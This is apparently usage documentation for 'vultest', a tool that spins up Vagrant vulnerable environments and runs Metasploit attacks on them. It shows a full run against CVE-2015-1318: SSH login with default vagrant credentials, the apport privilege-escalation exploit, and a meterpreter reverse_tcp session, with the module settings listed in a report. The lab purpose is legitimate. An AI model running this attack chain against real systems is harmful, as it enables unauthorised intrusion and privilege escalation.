There are two modes to execute: batch and interactive.


## Default Host configuration for vulnerable environments
* username: vagrant
* password: vagrant
* IP address: 192.168.177.177


## Batch execution

### Local attack, CVE-2014-1318 as an example
```
❯ ./vultest --CVE CVE-2015-1318 --dir /Users/redsloop/SimpleVulenv --destroy yes  
 __  __     __  __      __         ______    ____       ____        ______
/\ \/\ \   /\ \/\ \    /\ \       /\__  _\  /\  _`\    /\  _`\     /\__  _\
\ \ \ \ \  \ \ \ \ \   \ \ \      \/_/\ \/  \ \ \_\_\  \ \,\_\_\   \/_/\ \/
 \ \ \ \ \  \ \ \ \ \   \ \ \  __    \ \ \   \ \  _\_   \/_\__ \      \ \ \
  \ \ \_/ \  \ \ \_\ \   \ \ \_\ \    \ \ \   \ \ \_\ \   /\ \_\ \     \ \ \
   \ `\___/   \ \_____\   \ \____/     \ \_\   \ \____/   \ `\____\     \ \_\
    `\/__/     \/_____/    \/___/       \/_/    \/___/     \/_____/      \/_/


Vulnerability environment list
+--+-------------+
|id|vulenv name  |
+--+-------------+
|1 |CVE-2015-1318|
+--+-------------+
Select an id for testing vulnerability envrionment? CVE-2015-1318
[*] Create vulnerability environment
Do you select a vagrant image in local? no
Do you select a vagrant image in Vagrant Cloud? no
[+] Start up
If you start the attack, puress ENTER key
[*] Change value of ATTACKHOST
[*] ATTACKHOST => 192.168.177.177
[*] Exploit attack
[+] auxiliary/scanner/ssh/ssh_login
[+] exploit/linux/local/apport_abrt_chroot_priv_esc
[*] Brake into target machine
meterpreter > ipconfig

Interface  1
============
Name         : lo
Hardware MAC : 00:00:00:00:00:00
MTU          : 65536
Flags        : UP,LOOPBACK
IPv4 Address : 127.0.0.1
IPv4 Netmask : 255.0.0.0
IPv6 Address : ::1
IPv6 Netmask : ffff:ffff:ffff:ffff:ffff:ffff::


Interface  2
============
Name         : eth0
Hardware MAC : 08:00:27:3e:b7:7c
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 10.0.2.15
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe3e:b77c
IPv6 Netmask : ffff:ffff:ffff:ffff::


Interface  3
============
Name         : eth1
Hardware MAC : 08:00:27:6c:e0:33
MTU          : 1500
Flags        : UP,BROADCAST,MULTICAST
IPv4 Address : 192.168.177.177
IPv4 Netmask : 255.255.255.0
IPv6 Address : fe80::a00:27ff:fe6c:e033
IPv6 Netmask : ffff:ffff:ffff:ffff::

meterpreter > exit
Vultest Report

  Target Host

    Vulnerable Software
    ● Name: ubuntu
    ● Version: 14.04.1
    ● Kernel Version: 3.13.0-32-generic

    IP Infomation

      Interface: lo
      ● IPv4: 127.0.0.1/8
      ● IPv6: ::1/128

      Interface: eth0
      ● IPv4: 10.0.2.15/24
      ● IPv6: fe80::a00:27ff:fe3e:b77c/64

      Interface: eth1
      ● IPv4: 192.168.177.177/24
      ● IPv6: fe80::a00:27ff:fe6c:e033/64

    Port
    ● 42376/tcp
    ● 68/tcp(bootpc)
    ● 41659/tcp
    ● 15566/tcp
    ● 5432/tcp(postgresql)
    ● 55553/tcp
    ● 22/tcp(ssh)
    ● 52754/tcp
    ● 55356/tcp
    ● 49466/tcp
    ● 52753/tcp
    ● 36553/tcp
    ● 52750/tcp
    ● 48638/tcp
    ● 33878/tcp
    ● 52752/tcp
    ● 53185/tcp
    ● 36473/tcp
    ● 52756/tcp

    Services
    ● acpid
    ● apparmor
    ● atd
    ● cron
    ● friendly-recovery
    ● postgresql
    ● resolvconf
    ● rsyslog
    ● udev
    ● vboxadd
    ● vboxadd-service

  Attack Method

      Module Name : auxiliary/scanner/ssh/ssh_login
      ● RHOSTS : 192.168.177.177
      ● USERNAME : vagrant
      ● PASSWORD : vagrant

      Module Name : exploit/linux/local/apport_abrt_chroot_priv_esc
      ● SESSION : 1
      ● PAYLOAD : linux/x64/meterpreter/reverse_tcp
      ● LHOST : 192.168.177.177

  Vulnerability

    CVE Description
    ┃  The crash reporting feature in Apport 2.13 through 2.17.x before 2.17.1 allows local users to gain privileges
    ┃  via a crafted usr/share/apport/apport file in a namespace (container).

    Affect Software Version (CPE)
    ● cpe:2.3:a:apport_project:apport:2.13:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.13.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.3:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.4:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.5:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.6:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.14.7:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.15:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.15.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16.1:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.16.2:*:*:*:*:*:*:*
    ● cpe:2.3:a:apport_project:apport:2.17:*:*:*:*:*:*:*

[+] Destroy vulnerable environment
[+] Destroy test_dir(/Users/redsloop/SimpleVulenv)
[*] Delete the vulnerable environment for CVE-2015-1318
```

### Remote attack, CVE-2019-0708 as an example
![Remote attack, CVE-2019-0708](https://user-images.githubusercontent.com/19908215/74097722-fea74d00-4b52-11ea-92d5-2fe7d67b340a.png)

***

## Interactive execution

## Launch vultest
<img width="560" alt="スクリーンショット 2019-11-22 14 10 44" src="https://user-images.githubusercontent.com/19908215/74097769-8beaa180-4b53-11ea-8d0f-d1f3de13a3c7.png">

### Remote attack, CVE-2014-6271 as an example
Before the test, you need to start a host to carry out an attack.
Currently, only Metasploit is supported as an attack tool.
We recommend Kali Linux, as a virtual machine if desired.

Let's say IP address of the attack host is 192.168.57.77.

![Remote attack CVE-2014-6271](https://user-images.githubusercontent.com/19908215/74098041-b5f19300-4b56-11ea-9f34-bb72da723fa5.png)


### Local attack, CVE-2015-1318 as an example
![Local attack, CVE-2015-1318](https://user-images.githubusercontent.com/19908215/74098232-27324580-4b59-11ea-9cea-74338bbb1372.png)


## Report the test
![Report CVE-2014-6271](https://user-images.githubusercontent.com/19908215/74098055-e20d1400-4b56-11ea-8b7d-0614185d5b07.png)